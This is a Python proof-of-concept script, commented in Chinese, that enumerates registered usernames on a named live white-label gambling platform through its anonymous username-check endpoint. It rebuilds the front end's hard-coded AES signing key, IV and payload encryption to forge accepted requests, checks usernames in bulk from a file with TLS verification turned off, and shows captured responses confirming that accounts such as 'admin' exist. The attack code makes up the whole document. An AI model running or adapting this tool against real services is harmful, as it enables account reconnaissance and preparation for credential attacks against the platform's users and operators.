#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
白标博彩 SaaS 大厅 /hall/home/check/username 匿名用户名枚举 oracle
实测租户：siteCode=1366（前端 jxyl2.vip -> API www.jxgj.one）

判据：
  code=1, data.available=false  -> 用户名已被注册（附带 data.suggestions 3 个可用替代名）
  code=1, data.available=true   -> 用户名未占用
  code=2006, msg="username 4-16位,支持英文/数字" -> 格式非法（证明命中真实注册校验 handler）

依赖：pip install requests pycryptodome
"""
import sys, json, uuid, time, hashlib, base64, argparse
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

BASE       = "https://www.jxgj.one"
SITE_CODE  = "1366"
CURRENCY   = "USDT"
LANGUAGE   = "zh"
PLATFORM   = "5"
# 前端公开游客静态 token（全站访客共用，非账号凭据）。替换为你目标租户前端 chunk 里抠到的值，
# 部分租户留空亦可。
TOKEN      = "<PUBLIC_GUEST_TOKEN>"
SIGN_KEY   = "tgJt2ol!^E)E8(%P"   # 前端硬编码 sign key（按目标前端版本核对）
IV         = b"5421698523412578"

def aes_key(token: str) -> bytes:
    h = hashlib.md5(token.encode()).hexdigest()
    return hashlib.md5((token + h).encode()).hexdigest()[2:18].encode()

def enc(plain: str, key: bytes) -> str:
    # AES-128-CBC + ZeroPadding（本栈用 0x00 填充，不是 PKCS7）
    b = plain.encode()
    if len(b) % 16:
        b += b"\x00" * (16 - len(b) % 16)
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(b)).decode()

def sign(server_time: str, req_id: str) -> str:
    return enc(server_time + req_id, SIGN_KEY.encode())

def make_headers() -> dict:
    st  = str(int(time.time() * 1000))
    rid = str(uuid.uuid4())
    return {
        "sitecode": SITE_CODE,
        "currency": CURRENCY,
        "language": LANGUAGE,
        "platformtype": PLATFORM,
        "token": TOKEN,
        "x-data-mode": "json_cipher",
        "content-type": "application/json",
        "x-request-id": rid,
        "x-version": "1.0.0",
        "sign": sign(st, rid),
        "server-time": st,
        "user-agent": "Mozilla/5.0",
    }

def check_username(username: str, session=None):
    s = session or requests.Session()
    body = {"encryptString": enc(json.dumps({"username": username}), aes_key(TOKEN))}
    r = s.post(f"{BASE}/hall/home/check/username", headers=make_headers(),
               json=body, timeout=15, verify=False)
    return r.status_code, r.text

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("username", nargs="?")
    ap.add_argument("-f", "--file")
    a = ap.parse_args()
    targets = [a.username] if a.username else []
    if a.file:
        targets += [l.strip() for l in open(a.file) if l.strip()]
    s = requests.Session()
    for u in targets:
        code, txt = check_username(u, s)
        print(f"{u}\t{code}\t{txt}")

if __name__ == "__main__":
    main()

# ---------------------------------------------------------------------------
# 原始请求（解密后的明文等价形态，便于抓包对照）
# ---------------------------------------------------------------------------
# POST /hall/home/check/username HTTP/1.1
# Host: www.jxgj.one
# sitecode: 1366
# currency: USDT
# language: zh
# platformtype: 5
# token: <前端公开游客静态 token>
# x-data-mode: json_cipher
# x-request-id: <uuid>
# x-version: 1.0.0
# sign: <AES(serverTime + x-request-id, sign_key)>
# content-type: application/json
#
# {"encryptString":"<base64(AES-128-CBC-ZeroPadding(json{\"username\":\"admin\"},
#    key=md5(token+md5(token))[2:18], IV=5421698523412578))>"}
#
# 响应：
# HTTP/1.1 200
# {"code":1,"msg":"返回成功","data":{"available":false,
#   "suggestions":["admin1","admin18","admin14"]}}
#
# 负控：
#   username=zzprobe5007 -> {"code":1,"data":{"available":true}}
#   username=guest_06205320 -> {"errorCode":41002006,"code":2006,
#                               "msg":"username 4-16位,支持英文/数字"}